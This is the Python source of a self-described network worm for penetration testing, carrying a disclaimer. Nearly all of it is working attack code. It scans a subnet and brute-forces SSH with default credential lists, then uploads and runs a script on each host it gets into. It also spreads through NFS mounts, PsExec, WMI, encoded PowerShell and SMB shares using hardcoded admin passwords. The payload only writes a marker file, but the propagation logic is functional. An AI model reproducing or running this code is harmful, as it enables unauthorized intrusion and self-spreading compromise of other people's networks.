#!/usr/bin/env python3
"""
Advanced Network Worm for Penetration Testing

⚠️ FOR PENETRATION TESTING, AUTHORIZED ACCESS, AND EDUCATIONAL PURPOSES ONLY ⚠️

This tool is intended for:
- Authorized penetration testing
- Security research with proper authorization
- Educational purposes to learn about worm propagation and lateral movement

WARNING: Unauthorized use of network worms may be illegal. Only use on systems you own
or have explicit written permission to test. Use responsibly and ethically.
"""

import sys
import os
import json
import argparse
import logging
import threading
import time
import base64
import socket
import subprocess
from datetime import datetime
from pathlib import Path
import hashlib
import random
import string

# Optional imports with fallbacks
try:
    from scapy.all import ARP, Ether, srp
    HAS_SCAPY = True
except ImportError:
    HAS_SCAPY = False
    print("Warning: scapy not available. Network scanning disabled.")

try:
    import paramiko
    HAS_PARAMIKO = True
except ImportError:
    HAS_PARAMIKO = False
    print("Warning: paramiko not available. SSH spreading disabled.")

# Windows-specific imports
try:
    import wmi
    import win32net
    import win32api
    import pythoncom
    HAS_WINDOWS = True
except ImportError:
    HAS_WINDOWS = False

class NetworkWorm:
    def __init__(self, config_file='worm_config.json', log_file='worm.log', verbose=False):
        """
        Initialize the network worm.
        
        Args:
            config_file: Configuration file path
            log_file: Log file path
            verbose: Enable verbose logging
        """
        self.config_file = config_file
        self.log_file = log_file
        self.infected_hosts = []
        self.setup_logging(verbose)
        self.load_config()
        
    def setup_logging(self, verbose):
        """Setup logging configuration."""
        try:
            level = logging.DEBUG if verbose else logging.INFO
            logging.basicConfig(
                level=level,
                format='%(asctime)s - %(levelname)s - %(message)s',
                handlers=[
                    logging.FileHandler(self.log_file),
                    logging.StreamHandler(sys.stdout)
                ]
            )
            self.logger = logging.getLogger(__name__)
        except Exception as e:
            print(f"Error setting up logging: {e}")
            self.logger = None
    
    def log(self, message, level='info'):
        """Log a message."""
        if self.logger:
            if level == 'error':
                self.logger.error(message)
            elif level == 'warning':
                self.logger.warning(message)
            else:
                self.logger.info(message)
    
    def load_config(self):
        """Load configuration from file."""
        try:
            if os.path.exists(self.config_file):
                with open(self.config_file, 'r') as f:
                    self.config = json.load(f)
            else:
                self.config = self.default_config()
                self.save_config()
        except Exception as e:
            self.log(f"Error loading config: {e}", 'error')
            self.config = self.default_config()
    
    def default_config(self):
        """Get default configuration."""
        return {
            'ssh': {
                'enabled': True,
                'usernames': ['root', 'admin', 'kali', 'user'],
                'passwords': ['12345', '1234', 'password', 'admin', 'root'],
                'port': 22
            },
            'nfs': {
                'enabled': True,
                'mount_point': '/mnt'
            },
            'psexec': {
                'enabled': True,
                'username': 'admin',
                'password': 'admin'
            },
            'wmi': {
                'enabled': True,
                'username': 'admin',
                'password': 'admin'
            },
            'rdp': {
                'enabled': True,
                'username': 'admin',
                'password': 'admin'
            },
            'smb': {
                'enabled': True,
                'username': 'admin',
                'password': 'admin'
            },
            'payload': {
                'file': 'infected.txt',
                'message': 'This system has been infected.'
            },
            'network': {
                'scan_range': '192.168.1.0/24',
                'threads': 10
            }
        }
    
    def save_config(self):
        """Save configuration to file."""
        try:
            with open(self.config_file, 'w') as f:
                json.dump(self.config, f, indent=2)
        except Exception as e:
            self.log(f"Error saving config: {e}", 'error')
    
    def generate_worm_code(self, payload_type='python'):
        """
        Generate worm code for propagation.
        
        Args:
            payload_type: Type of payload ('python', 'bash', 'powershell')
        """
        if payload_type == 'python':
            return '''import os
import subprocess
import socket
import threading

def payload():
    home_dir = os.path.expanduser('~')
    infected_file = os.path.join(home_dir, 'infected.txt')
    with open(infected_file, 'w') as f:
        f.write("This system has been infected.")
    print("Payload executed: infected.txt created.")

def main():
    payload()

if __name__ == '__main__':
    main()
'''
        elif payload_type == 'bash':
            return '''#!/bin/bash
HOME_DIR=$HOME
echo "This system has been infected." > "$HOME_DIR/infected.txt"
echo "Payload executed: infected.txt created."
'''
        elif payload_type == 'powershell':
            return '''$path = "$env:USERPROFILE\\infected.txt"
$content = "This system has been infected."
New-Item -Path $path -ItemType 'file' -Value $content -Force
Write-Host "Payload executed: infected.txt created."
'''
        return ''
    
    def execute_payload(self):
        """Execute payload on current system."""
        try:
            home_dir = os.path.expanduser('~')
            infected_file = os.path.join(home_dir, self.config['payload']['file'])
            with open(infected_file, 'w') as f:
                f.write(self.config['payload']['message'])
            self.log(f"Payload executed: {infected_file} created")
            return True
        except Exception as e:
            self.log(f"Error executing payload: {e}", 'error')
            return False
    
    def scan_network(self, ip_range):
        """
        Scan network for alive hosts.
        
        Args:
            ip_range: IP range to scan (e.g., '192.168.1.0/24')
            
        Returns:
            List of alive host IPs
        """
        if not HAS_SCAPY:
            self.log("Scapy not available, using ping scan", 'warning')
            return self.ping_scan(ip_range)
        
        alive_hosts = []
        try:
            self.log(f"Scanning network: {ip_range}")
            arp = ARP(pdst=ip_range)
            ether = Ether(dst='ff:ff:ff:ff:ff:ff')
            packet = ether / arp
            
            result = srp(packet, timeout=2, verbose=0)[0]
            
            for sent, received in result:
                alive_hosts.append(received.psrc)
                self.log(f"Found alive host: {received.psrc}")
            
            return alive_hosts
        except Exception as e:
            self.log(f"Error scanning network: {e}", 'error')
            return []
    
    def ping_scan(self, ip_range):
        """Fallback ping scan if scapy is not available."""
        alive_hosts = []
        base_ip = ip_range.split('/')[0]
        base = '.'.join(base_ip.split('.')[:-1])
        
        for i in range(1, 255):
            ip = f"{base}.{i}"
            try:
                result = subprocess.run(
                    ['ping', '-c', '1', '-W', '1', ip],
                    capture_output=True,
                    timeout=2
                )
                if result.returncode == 0:
                    alive_hosts.append(ip)
                    self.log(f"Found alive host: {ip}")
            except:
                pass
        
        return alive_hosts
    
    def spread_ssh(self, target_ip):
        """
        Spread via SSH.
        
        Args:
            target_ip: Target IP address
        """
        if not HAS_PARAMIKO:
            self.log(f"SSH spreading disabled (paramiko not available)", 'warning')
            return False
        
        if not self.config['ssh']['enabled']:
            return False
        
        try:
            self.log(f"Attempting SSH exploit on {target_ip}")
            usernames = self.config['ssh']['usernames']
            passwords = self.config['ssh']['passwords']
            port = self.config['ssh']['port']
            
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            worm_code = self.generate_worm_code('python')
            
            for username in usernames:
                for password in passwords:
                    try:
                        client.connect(target_ip, username=username, password=password, port=port, timeout=5)
                        self.log(f"SSH connection successful: {target_ip} ({username}:{password})")
                        
                        # Upload worm
                        sftp = client.open_sftp()
                        try:
                            with sftp.file('/tmp/worm.py', 'w') as f:
                                f.write(worm_code)
                        except:
                            # Try alternative path
                            with sftp.file('/tmp/worm.py', 'w') as f:
                                f.write(worm_code)
                        sftp.close()
                        
                        # Execute worm
                        stdin, stdout, stderr = client.exec_command('python3 /tmp/worm.py')
                        stdout_output = stdout.read().decode()
                        stderr_output = stderr.read().decode()
                        
                        self.log(f'SSH exploit succeeded on {target_ip}')
                        if stdout_output:
                            self.log(f'STDOUT: {stdout_output}')
                        if stderr_output:
                            self.log(f'STDERR: {stderr_output}')
                        
                        # Verify infection
                        stdin, stdout, stderr = client.exec_command('echo $HOME')
                        home_dir = stdout.read().decode().strip()
                        infected_file = f'{home_dir}/infected.txt'
                        
                        sftp = client.open_sftp()
                        try:
                            sftp.stat(infected_file)
                            self.log(f'{infected_file} exists on {target_ip} - INFECTED')
                            self.infected_hosts.append(target_ip)
                        except FileNotFoundError:
                            self.log(f'{infected_file} does not exist on {target_ip}')
                        sftp.close()
                        
                        client.close()
                        return True
                        
                    except paramiko.AuthenticationException:
                        continue
                    except Exception as e:
                        self.log(f"SSH error on {target_ip}: {e}", 'debug')
                        continue
            
            return False
        except Exception as e:
            self.log(f"Error in SSH exploit: {e}", 'error')
            return False
    
    def spread_nfs(self, target_ip):
        """
        Spread via NFS.
        
        Args:
            target_ip: Target IP address
        """
        if not self.config['nfs']['enabled']:
            return False
        
        try:
            self.log(f'Attempting NFS exploit on {target_ip}')
            
            # Check NFS exports
            result = subprocess.run(
                ['showmount', '-e', target_ip],
                capture_output=True,
                timeout=5
            )
            
            if result.returncode != 0:
                return False
            
            mount_point = self.config['nfs']['mount_point']
            
            # Mount NFS share
            subprocess.run(['mount', '-t', 'nfs', f'{target_ip}:/export', mount_point], timeout=5)
            
            # Write worm
            payload = self.generate_worm_code('python')
            with open(f'{mount_point}/worm.py', 'w') as f:
                f.write(payload)
            
            # Unmount
            subprocess.run(['umount', mount_point], timeout=5)
            
            self.log(f"NFS exploit succeeded on {target_ip}")
            return True
            
        except Exception as e:
            self.log(f"Error in NFS exploit: {e}", 'error')
            return False
    
    def spread_psexec(self, target_ip, username=None, password=None):
        """
        Spread via PsExec (Windows).
        
        Args:
            target_ip: Target IP address
            username: Username (optional)
            password: Password (optional)
        """
        if not self.config['psexec']['enabled']:
            return False
        
        if not HAS_WINDOWS:
            self.log("PsExec spreading requires Windows", 'warning')
            return False
        
        try:
            self.log(f'Attempting PsExec lateral movement on {target_ip}')
            username = username or self.config['psexec']['username']
            password = password or self.config['psexec']['password']
            
            payload = self.generate_worm_code('powershell')
            with open('worm.bat', 'w') as f:
                f.write(payload)
            
            result = subprocess.run(
                [f'psexec', f'\\\\{target_ip}', '-u', username, '-p', password, '-c', 'worm.py'],
                capture_output=True,
                timeout=10
            )
            
            if result.returncode == 0:
                self.log(f"PsExec lateral movement succeeded on {target_ip}")
                return True
            else:
                self.log(f"PsExec failed on {target_ip}", 'warning')
                return False
                
        except Exception as e:
            self.log(f'Error in PsExec exploit: {e}', 'error')
            return False
    
    def spread_wmi(self, target_ip, username=None, password=None):
        """
        Spread via WMI (Windows).
        
        Args:
            target_ip: Target IP address
            username: Username (optional)
            password: Password (optional)
        """
        if not self.config['wmi']['enabled']:
            return False
        
        if not HAS_WINDOWS:
            self.log("WMI spreading requires Windows", 'warning')
            return False
        
        try:
            self.log(f'Attempting WMI lateral movement on {target_ip}')
            username = username or self.config['wmi']['username']
            password = password or self.config['wmi']['password']
            
            pythoncom.CoInitialize()
            connection = wmi.WMI(target_ip, user=username, password=password)
            process_startup = connection.Win32_ProcessStartup.new()
            
            payload_cmd = 'cmd.exe /c "echo This system is infected. > %USERPROFILE%\\infected.txt"'
            process_id, result = connection.Win32_Process.Create(
                CommandLine=payload_cmd,
                ProcessStartupInformation=process_startup
            )
            
            if result == 0:
                self.log(f'WMI lateral movement succeeded on {target_ip}, process ID: {process_id}')
                return True
            else:
                self.log(f'WMI lateral movement failed on {target_ip}, error code: {result}', 'warning')
                return False
                
        except Exception as e:
            self.log(f'Error in WMI lateral movement: {e}', 'error')
            return False
    
    def spread_rdp(self, target_ip):
        """
        Spread via RDP (Windows).
        
        Args:
            target_ip: Target IP address
        """
        if not self.config['rdp']['enabled']:
            return False
        
        if not HAS_WINDOWS:
            self.log("RDP spreading requires Windows", 'warning')
            return False
        
        try:
            self.log(f"Attempting RDP exploit on {target_ip}")
            
            powershell_script = f'''
$path = "$env:USERPROFILE\\{self.config['payload']['file']}";
$content = "{self.config['payload']['message']}";
New-Item -Path $path -ItemType 'file' -Value $content -Force;
'''
            
            encoded_script = base64.b64encode(powershell_script.encode('utf-16le')).decode()
            
            username = self.config['rdp']['username']
            password = self.config['rdp']['password']
            
            # Store credentials
            subprocess.run(['cmdkey', '/generic:TERMSRV/' + target_ip, '/user:' + username, '/pass:' + password], timeout=5)
            
            # Execute via PsExec
            payload = f'powershell -EncodedCommand {encoded_script}'
            result = subprocess.run(
                ['psexec', f'\\\\{target_ip}', '-u', username, '-p', password, payload],
                capture_output=True,
                timeout=10
            )
            
            if result.returncode == 0:
                self.log(f'RDP exploit executed on {target_ip}')
                return True
            else:
                return False
                
        except Exception as e:
            self.log(f'Error in RDP exploit: {e}', 'error')
            return False
    
    def spread_smb(self, target_ip):
        """
        Spread via SMB (Windows).
        
        Args:
            target_ip: Target IP address
        """
        if not self.config['smb']['enabled']:
            return False
        
        try:
            self.log(f"Attempting SMB exploit on {target_ip}")
            username = self.config['smb']['username']
            password = self.config['smb']['password']
            
            # Try to copy file via SMB
            payload = self.generate_worm_code('powershell')
            with open('worm.ps1', 'w') as f:
                f.write(payload)
            
            # Use smbclient or similar
            result = subprocess.run(
                ['smbclient', f'\\\\{target_ip}\\C$', '-U', f'{username}%{password}', '-c', 'put worm.ps1'],
                capture_output=True,
                timeout=10
            )
            
            if result.returncode == 0:
                self.log(f"SMB exploit succeeded on {target_ip}")
                return True
            else:
                return False
                
        except Exception as e:
            self.log(f"Error in SMB exploit: {e}", 'error')
            return False
    
    def spread_to_host(self, target_ip):
        """
        Attempt all spreading methods on a target host.
        
        Args:
            target_ip: Target IP address
        """
        self.log(f"\n[+] Attempting to spread to {target_ip}")
        
        threads = []
        
        if self.config['ssh']['enabled']:
            thread = threading.Thread(target=self.spread_ssh, args=(target_ip,), daemon=True)
            thread.start()
            threads.append(thread)
        
        if self.config['nfs']['enabled']:
            thread = threading.Thread(target=self.spread_nfs, args=(target_ip,), daemon=True)
            thread.start()
            threads.append(thread)
        
        if self.config['psexec']['enabled']:
            thread = threading.Thread(target=self.spread_psexec, args=(target_ip,), daemon=True)
            thread.start()
            threads.append(thread)
        
        if self.config['wmi']['enabled']:
            thread = threading.Thread(target=self.spread_wmi, args=(target_ip,), daemon=True)
            thread.start()
            threads.append(thread)
        
        if self.config['rdp']['enabled']:
            thread = threading.Thread(target=self.spread_rdp, args=(target_ip,), daemon=True)
            thread.start()
            threads.append(thread)
        
        if self.config['smb']['enabled']:
            thread = threading.Thread(target=self.spread_smb, args=(target_ip,), daemon=True)
            thread.start()
            threads.append(thread)
        
        # Wait for all threads
        for thread in threads:
            thread.join(timeout=30)
    
    def run(self, ip_range=None):
        """
        Main execution loop.
        
        Args:
            ip_range: IP range to scan (optional)
        """
        # Execute payload on current system
        self.execute_payload()
        
        # Scan network
        scan_range = ip_range or self.config['network']['scan_range']
        target_ips = self.scan_network(scan_range)
        
        if not target_ips:
            self.log("No targets found.", 'warning')
            return
        
        self.log(f'Targets found: {len(target_ips)} hosts')
        
        # Spread to all targets
        max_threads = self.config['network']['threads']
        semaphore = threading.Semaphore(max_threads)
        
        def spread_with_limit(ip):
            semaphore.acquire()
            try:
                self.spread_to_host(ip)
            finally:
                semaphore.release()
        
        threads = []
        for ip in target_ips:
            thread = threading.Thread(target=spread_with_limit, args=(ip,), daemon=True)
            thread.start()
            threads.append(thread)
        
        # Wait for all threads
        for thread in threads:
            thread.join()
        
        # Summary
        self.log(f"\n[+] Infection Summary:")
        self.log(f"    Total targets: {len(target_ips)}")
        self.log(f"    Infected hosts: {len(self.infected_hosts)}")
        if self.infected_hosts:
            self.log(f"    Infected IPs: {', '.join(self.infected_hosts)}")

def main():
    """Main function."""
    parser = argparse.ArgumentParser(
        description='Advanced Network Worm for Penetration Testing',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
⚠️ FOR PENETRATION TESTING, AUTHORIZED ACCESS, AND EDUCATIONAL PURPOSES ONLY ⚠️

Examples:
  python3 worm.py
  python3 worm.py --range 192.168.1.0/24
  python3 worm.py --config my_config.json --verbose
        """
    )
    
    parser.add_argument(
        '--range', '-r',
        type=str,
        help='IP range to scan (e.g., 192.168.1.0/24)'
    )
    
    parser.add_argument(
        '--config', '-c',
        type=str,
        default='worm_config.json',
        help='Configuration file (default: worm_config.json)'
    )
    
    parser.add_argument(
        '--log', '-l',
        type=str,
        default='worm.log',
        help='Log file (default: worm.log)'
    )
    
    parser.add_argument(
        '--verbose', '-v',
        action='store_true',
        help='Enable verbose logging'
    )
    
    args = parser.parse_args()
    
    # Create and run worm
    worm = NetworkWorm(
        config_file=args.config,
        log_file=args.log,
        verbose=args.verbose
    )
    
    try:
        worm.run(ip_range=args.range)
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user")
        sys.exit(0)

if __name__ == '__main__':
    main()
